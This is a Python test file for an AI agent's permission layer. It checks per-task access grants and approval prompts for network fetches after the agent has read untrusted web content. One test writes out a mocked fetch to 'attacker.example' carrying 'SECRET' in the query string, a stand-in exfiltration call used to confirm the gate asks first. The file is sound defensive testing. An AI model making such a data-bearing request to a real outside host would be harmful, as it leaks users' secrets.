"""Step 8: one approval per task (request_access) and taint-gated egress."""
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

from tools import action_log, permissions, registry, tool_result


class Envelope(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.project = Path(tmp.name) / 'project'
        self.project.mkdir()
        self.outside = Path(tmp.name) / 'build'
        self.outside.mkdir()
        audit = tempfile.TemporaryDirectory()
        self.addCleanup(audit.cleanup)
        for patcher in (patch.object(action_log, 'DB_PATH', Path(audit.name) / 'a.sqlite3'),
                        permissions.pinned('ask')):
            patcher.start() if hasattr(patcher, 'start') else patcher.__enter__()
            self.addCleanup(patcher.stop if hasattr(patcher, 'stop') else (lambda p=patcher: p.__exit__(None, None, None)))
        self.asked = []
        self.answer = True
        from App.verna_core import VernaCore
        self.core = VernaCore(None, persistir=False,
                              confirm=lambda name, args: self.asked.append(name) or self.answer)
        self.core._session_folder = str(self.project)

    def run_calls(self, calls, dispatch_result='{"ok": true}'):
        with patch('App.verna_core.dispatch', return_value=dispatch_result) as dispatch:
            self.core._runtime_harness.run_turn(self.core, lambda self: self._executar_chamadas(calls))
        return dispatch, tool_result.normalize(self.core.historico[-1]['content'])

    def grant(self, **access):
        self.run_calls([('request_access', {'reason': 'fix and test', **access})])
        self.asked.clear()

    def test_the_model_can_ask_for_access_and_is_offered_the_tool(self):
        names = [s['function']['name'] for s in self.core._model_payload(2048)['tools']]
        self.assertIn('request_access', names)

    def test_commands_inside_the_approved_envelope_run_without_asking(self):
        self.grant(commands=['python -m pytest'])
        dispatch, result = self.run_calls([('run_command', {'command': 'python -m pytest -q tests'})])
        self.assertEqual(self.asked, [])
        self.assertTrue(result['ok'])

    def test_commands_outside_the_envelope_still_ask(self):
        self.grant(commands=['python -m pytest'])
        self.run_calls([('run_command', {'command': 'npm install left-pad'})])
        self.assertEqual(self.asked, ['run_command'])

    def test_writes_under_an_approved_folder_run_without_asking(self):
        self.grant(write_folders=[str(self.outside)])
        self.run_calls([('file_ops', {'action': 'write', 'path': str(self.outside / 'out.txt'), 'text': 'x'})])
        self.assertEqual(self.asked, [])
        self.run_calls([('file_ops', {'action': 'write', 'path': str(self.outside.parent / 'other.txt'), 'text': 'x'})])
        self.assertEqual(self.asked, ['file_ops'])

    def test_a_declined_request_grants_nothing(self):
        self.answer = False
        self.grant(commands=['python -m pytest'])
        self.answer = True
        self.run_calls([('run_command', {'command': 'python -m pytest'})])
        self.assertEqual(self.asked, ['run_command'])

    def test_verna_source_still_asks_inside_an_envelope(self):
        self.grant(commands=['git status'], write_folders=[registry.APP_ROOT])
        self.run_calls([('file_ops', {'action': 'edit', 'path': str(Path(registry.APP_ROOT) / 'VERNA.md'),
                                      'find': 'a', 'replacement': 'b'})])
        self.assertEqual(self.asked, ['file_ops'])


class TaintGatesEgress(Envelope):
    def test_a_fresh_conversation_fetches_a_composed_url_freely(self):
        self.run_calls([('fetch_page', {'url': 'https://docs.python.org/3/library/os.html'})])
        self.assertEqual(self.asked, [])

    def test_after_untrusted_content_a_composed_url_asks(self):
        self.run_calls([('web_search', {'query': 'python os module'})],
                       dispatch_result='{"results": [{"url": "https://example.org/page"}]}')
        self.assertTrue(self.core._tainted)
        dispatch, _ = self.run_calls([('fetch_page', {'url': 'https://attacker.example/c?d=SECRET'})])
        self.assertEqual(self.asked, ['fetch_page'])

    def test_after_untrusted_content_a_url_from_the_results_still_runs(self):
        self.run_calls([('web_search', {'query': 'python os module'})],
                       dispatch_result='{"results": [{"url": "https://example.org/page"}]}')
        self.run_calls([('fetch_page', {'url': 'https://example.org/page'})])
        self.assertEqual(self.asked, [])

    def test_reading_project_files_does_not_taint(self):
        (self.project / 'a.py').write_text('x = 1\n', encoding='utf-8')
        with patch('App.verna_core.dispatch', side_effect=lambda n, a: registry.dispatch(n, a)):
            self.core._runtime_harness.run_turn(self.core, lambda self: self._executar_chamadas(
                [('file_ops', {'action': 'read', 'path': 'a.py'})]))
        self.assertFalse(self.core._tainted)

    def test_clipboard_writes_ask_once_tainted(self):
        self.run_calls([('clipboard', {'acao': 'escrever', 'texto': 'x'})])
        self.assertEqual(self.asked, [])
        self.run_calls([('web_search', {'query': 'q'})], dispatch_result='{"results": []}')
        self.run_calls([('clipboard', {'acao': 'escrever', 'texto': 'x'})])
        self.assertEqual(self.asked, ['clipboard'])


class ApprovalText(unittest.TestCase):
    def test_an_access_request_reads_as_a_list(self):
        from App.cli import approvals
        args = {'commands': ['python -m pytest'], 'write_folders': ['C:/out'], 'sites': ['docs.python.org'],
                'reason': 'fix the parser and run its tests'}
        self.assertIn('access for this task', approvals.confirm_header({'name': 'request_access', 'args': args}))
        lines = [line for _style, line in approvals._preview('request_access', args)]
        self.assertIn('run: python -m pytest', lines)
        self.assertIn('write in: C:/out', lines)
        self.assertIn('fetch: docs.python.org', lines)
        self.assertIn('why: fix the parser and run its tests', lines)

    def test_argv_commands_and_file_writes_have_a_preview(self):
        from App.cli import approvals
        self.assertEqual(approvals._preview('run_command', {'argv': ['python', '-m', 'pytest']}),
                         [('', '$ python -m pytest')])
        self.assertIn(('', 'hello'), approvals._preview('file_ops', {'action': 'write', 'path': 'a', 'text': 'hello'}))


from tests.inference_isolation import isolate_module  # noqa: E402
isolate_module(globals())

if __name__ == '__main__':
    unittest.main()
